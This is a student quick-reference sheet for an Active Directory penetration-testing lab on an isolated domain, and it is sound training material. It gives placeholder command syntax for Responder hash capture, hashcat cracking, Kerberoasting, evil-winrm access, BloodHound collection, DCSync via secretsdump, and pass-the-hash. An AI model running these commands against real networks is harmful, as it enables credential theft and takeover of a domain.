---
id: LAB-04-QUICK
title: LAB-04 Quick Reference
type: lab-quick-reference
status: in-review
version: 0.9.0
owner: course-owner
audience:
  - student
export: include
last_reviewed: 2026-07-29
tags: []
lab: LAB-04
modules:
  - M08
  - M09
  - M10
  - M11
  - M12
---

# Proving Grounds — Quick Reference

> [!important] Methodology reference
> Tools, syntax, and evidence structure without naming the productive attack path. Discover relevant accounts, hosts, tasks, files, and delegated groups through enumeration.

**Cadre guide:** Available to instructors in the master repository.

## Environment

| Hostname | Address | Role |
|---|---:|---|
| `COM-DC01` | `10.77.10.10` | Domain Controller, DNS, case archive |
| `COM-TEMP01` | `10.77.10.20` | Administrative workstation |
| `COM-FIELD01` | `10.77.10.30` | Field workstation |
| Kali | Unused subnet address | Testing system |

```text
Domain:      temps-commission.local
NetBIOS:     TEMPS-COMMISSIO
DNS:         10.77.10.10
Network:     10.77.10.0/24
```

Recommended `/etc/hosts`:

```text
10.77.10.10 COM-DC01 COM-DC01.temps-commission.local temps-commission.local
10.77.10.20 COM-TEMP01 COM-TEMP01.temps-commission.local
10.77.10.30 COM-FIELD01 COM-FIELD01.temps-commission.local
```

## 1. Workspace

```bash
mkdir -p ~/labs/proving-grounds/{scans,responder,hashes,ldap,bloodhound,loot,notes}
cd ~/labs/proving-grounds
```

Evidence table:

| Stage | Command | Evidence | Conclusion |
|---|---|---|---|
| Discovery |  |  |  |
| Credential capture |  |  |  |
| Domain enumeration |  |  |  |
| Service-account testing |  |  |  |
| Host access |  |  |  |
| Privilege analysis |  |  |  |
| Final validation |  |  |  |

## 2. Network and Domain Discovery

```bash
ip -brief address
ip route
ping -c 1 10.77.10.10
nslookup temps-commission.local 10.77.10.10
nslookup COM-DC01.temps-commission.local 10.77.10.10
```

Baseline:

```bash
sudo nmap -n -Pn -sS -sV -O \
  -p 53,80,88,135,139,389,445,464,593,636,3268,3269,3389,5985 \
  10.77.10.10 10.77.10.20 10.77.10.30 \
  -oA scans/temps-baseline
```

Full scan:

```bash
sudo nmap -n -Pn -sS -p- --min-rate 1000 \
  <TARGET> -oA scans/<TARGET>-full
```

## 3. Name-Resolution Capture

Identify interface:

```bash
ip -brief address
```

Start Responder only on the isolated interface:

```bash
sudo responder -I <LAB_INTERFACE> -dwv
```

Store captured material under:

```text
~/labs/proving-grounds/responder/
```

Remember:

```text
NetNTLMv2 challenge-response != NTLM password hash
Captured challenge-response is normally cracked offline
Never capture or relay outside the authorized lab
```

Typical NetNTLMv2 cracking:

```bash
hashcat -m 5600 hashes/<CAPTURE_FILE> <WORDLIST>
hashcat -m 5600 hashes/<CAPTURE_FILE> <WORDLIST> --show
```

## 4. Credential Validation

SMB:

```bash
nxc smb 10.77.10.10 10.77.10.20 10.77.10.30 \
  -d TEMPS-COMMISSIO \
  -u '<USER>' \
  -p '<PASSWORD>'
```

LDAP:

```bash
nxc ldap 10.77.10.10 \
  -d temps-commission.local \
  -u '<USER>' \
  -p '<PASSWORD>'
```

LDAPS:

```bash
nxc ldap COM-DC01.temps-commission.local \
  -d TEMPS-COMMISSIO \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --port 636
```

Valid authentication does not automatically mean administrative access.

## 5. Domain Enumeration

Users:

```bash
nxc ldap 10.77.10.10 \
  -d temps-commission.local \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --users
```

Groups:

```bash
nxc ldap 10.77.10.10 \
  -d temps-commission.local \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --groups
```

Computers:

```bash
nxc ldap 10.77.10.10 \
  -d temps-commission.local \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --computers
```

Password policy:

```bash
nxc smb 10.77.10.10 \
  -d TEMPS-COMMISSIO \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --pass-pol
```

LDAP attributes:

```bash
ldapsearch -x \
  -H ldap://10.77.10.10 \
  -D '<USER>@temps-commission.local' \
  -w '<PASSWORD>' \
  -b 'DC=temps-commission,DC=local' \
  '(&(objectCategory=person)(objectClass=user))' \
  sAMAccountName description memberOf servicePrincipalName
```

Review descriptions, service accounts, SPNs, delegated groups, and workstation roles.

## 6. Kerberoasting

List SPNs:

```bash
impacket-GetUserSPNs \
  temps-commission.local/<USER>:'<PASSWORD>' \
  -dc-ip 10.77.10.10
```

Request tickets:

```bash
impacket-GetUserSPNs \
  temps-commission.local/<USER>:'<PASSWORD>' \
  -dc-ip 10.77.10.10 \
  -request \
  -outputfile hashes/kerberoast.hashes
```

Crack after confirming type:

```bash
hashcat -m 13100 \
  hashes/kerberoast.hashes \
  <WORDLIST>
```

Show:

```bash
hashcat -m 13100 \
  hashes/kerberoast.hashes \
  <WORDLIST> \
  --show
```

Document account, SPN, encryption type, privilege, and credential scope.

## 7. SMB and WinRM

SMB shares:

```bash
nxc smb 10.77.10.10 10.77.10.20 10.77.10.30 \
  -d TEMPS-COMMISSIO \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --shares
```

WinRM:

```bash
nxc winrm 10.77.10.20 10.77.10.30 \
  -d TEMPS-COMMISSIO \
  -u '<USER>' \
  -p '<PASSWORD>'
```

Interactive:

```bash
evil-winrm \
  -i <WORKSTATION_IP> \
  -u '<USER>' \
  -p '<PASSWORD>'
```

Inside:

```powershell
whoami
whoami /all
hostname
ipconfig /all
```

Test both workstations separately.

## 8. Windows Enumeration

Identity and network:

```cmd
whoami /all
hostname
systeminfo
ipconfig /all
route print
arp -a
netstat -ano
```

Users and groups:

```cmd
net user
net localgroup Administrators
whoami /groups
```

PowerShell:

```powershell
Get-LocalUser
Get-LocalGroupMember Administrators
```

Shares and connections:

```cmd
net share
net use
```

Services:

```powershell
Get-CimInstance Win32_Service |
  Select-Object Name,StartName,State,PathName |
  Sort-Object StartName
```

Look for domain service identities, unusual paths, and privileged services.

## 9. Scheduled Tasks

```cmd
schtasks /query /fo LIST /v
```

PowerShell overview:

```powershell
Get-ScheduledTask |
  ForEach-Object {
    [pscustomobject]@{
      TaskName = $_.TaskName
      User     = $_.Principal.UserId
      RunLevel = $_.Principal.RunLevel
      Actions  = ($_.Actions | ForEach-Object Execute) -join ';'
    }
  } | Format-Table -AutoSize
```

Inspect candidate:

```powershell
Get-ScheduledTask -TaskName '<TASK_NAME>' | Format-List *
Get-ScheduledTaskInfo -TaskName '<TASK_NAME>'
schtasks /query /tn '<TASK_NAME>' /v /fo list
```

Record task identity, trigger, executable/script, run level, result, and whether it can be modified or triggered.

## 10. File and Directory ACLs

```cmd
icacls C:\Path
icacls C:\Path\file.ps1
```

```powershell
Get-Acl C:\Path\file.ps1 | Format-List
(Get-Acl C:\Path\file.ps1).Access |
  Format-Table IdentityReference,FileSystemRights,AccessControlType,IsInherited
```

Search scripts:

```powershell
Get-ChildItem C:\ -Filter *.ps1 -Recurse -ErrorAction SilentlyContinue
```

A writable script matters only when a more privileged process executes it.

## 11. Local vs Domain Identity

```text
TEMPS-COMMISSIO\user = domain principal
COM-TEMP01\user      = local principal
COM-FIELD01\user     = local principal
.\user               = local principal on current host
```

```cmd
whoami
whoami /user
whoami /groups
wmic useraccount get name,domain,sid
```

Do not assume identical visible usernames share password, SID, or privilege.

## 12. BloodHound

NetExec:

```bash
nxc ldap 10.77.10.10 \
  -d temps-commission.local \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --bloodhound \
  --collection All \
  --dns-server 10.77.10.10
```

BloodHound Python:

```bash
bloodhound-python \
  -u '<USER>' \
  -p '<PASSWORD>' \
  -d temps-commission.local \
  -ns 10.77.10.10 \
  -c All \
  --zip
```

Review:

- outbound control;
- AddMember, GenericAll, GenericWrite, WriteDacl, WriteOwner;
- replication rights;
- local administrator relationships;
- shortest paths;
- protected groups and `adminCount`.

Validate graph edges with native tools.

## 13. Native AD and ACL Inspection

PowerView where available:

```powershell
Get-DomainUser -Identity '<USER>'
Get-DomainGroup -Identity '<GROUP>'
Get-DomainGroupMember -Identity '<GROUP>'
Get-DomainObjectAcl -Identity '<OBJECT>' -ResolveGUIDs
```

Native:

```powershell
Get-ADUser '<USER>' -Properties *
Get-ADGroup '<GROUP>' -Properties Member,MemberOf,adminCount
Get-ADGroupMember '<GROUP>'
```

ACLs:

```cmd
dsacls "CN=<GROUP>,OU=<OU>,DC=temps-commission,DC=local"
dsacls "DC=temps-commission,DC=local"
```

## 14. Replication Rights and DCSync

Relevant rights:

```text
Replicating Directory Changes
Replicating Directory Changes All
Replicating Directory Changes In Filtered Set
```

Targeted validation:

```bash
impacket-secretsdump \
  'TEMPS-COMMISSIO/<USER>:<PASSWORD>@10.77.10.10' \
  -just-dc-user krbtgt
```

Interpretation:

```text
Access denied: principal lacks replication rights.
krbtgt material returned: DCSync capability proven.
```

Use targeted validation before broader extraction. Delete output during reset.

## 15. Hash Validation

When authorized:

```bash
nxc smb 10.77.10.10 \
  -d TEMPS-COMMISSIO \
  -u '<PRIVILEGED_USER>' \
  -H '<NTLM_HASH>'
```

Do not expose hashes in screenshots, shared notes, or commits.

## 16. Dead Ends and Noise

Potential noise:

- local SAM hashes;
- disabled local Administrator hashes;
- LSA secrets;
- machine-account secrets;
- DCC2/MSCache v2;
- same visible local/domain username;
- blocked LSASS dumping;
- valid SMB credentials without WinRM;
- admin access to a workstation with no productive path.

Ask:

```text
Is it reusable?
Where is it valid?
What exact privilege does it provide?
Does it create a new edge toward the objective?
```

## 17. Common Mistakes

- Mixing FQDN and NetBIOS fields incorrectly.
- Failing to use the DC as DNS.
- Assuming valid credentials mean admin access.
- Enumerating only one workstation.
- Ignoring task execution identities.
- Finding a writable file without proving privileged execution.
- Trusting a BloodHound edge without ACL validation.
- Confusing DCSync with DC local admin.
- Leaving modified scripts or memberships.
- Keeping extracted domain material in the vault.

## 18. Completion

- [ ] Domain and DNS verified.
- [ ] Name-resolution capture investigated.
- [ ] Credentials validated carefully.
- [ ] Users, groups, computers, and SPNs enumerated.
- [ ] Kerberoasting completed where applicable.
- [ ] SMB and WinRM tested across both workstations.
- [ ] Each workstation enumerated independently.
- [ ] Tasks and service identities reviewed.
- [ ] Writable files and directories reviewed.
- [ ] BloodHound collection completed.
- [ ] Delegated rights validated.
- [ ] Replication rights tested only when justified.
- [ ] Final proof recorded.
- [ ] Modified objects and files restored.
- [ ] Extracted credential material deleted.
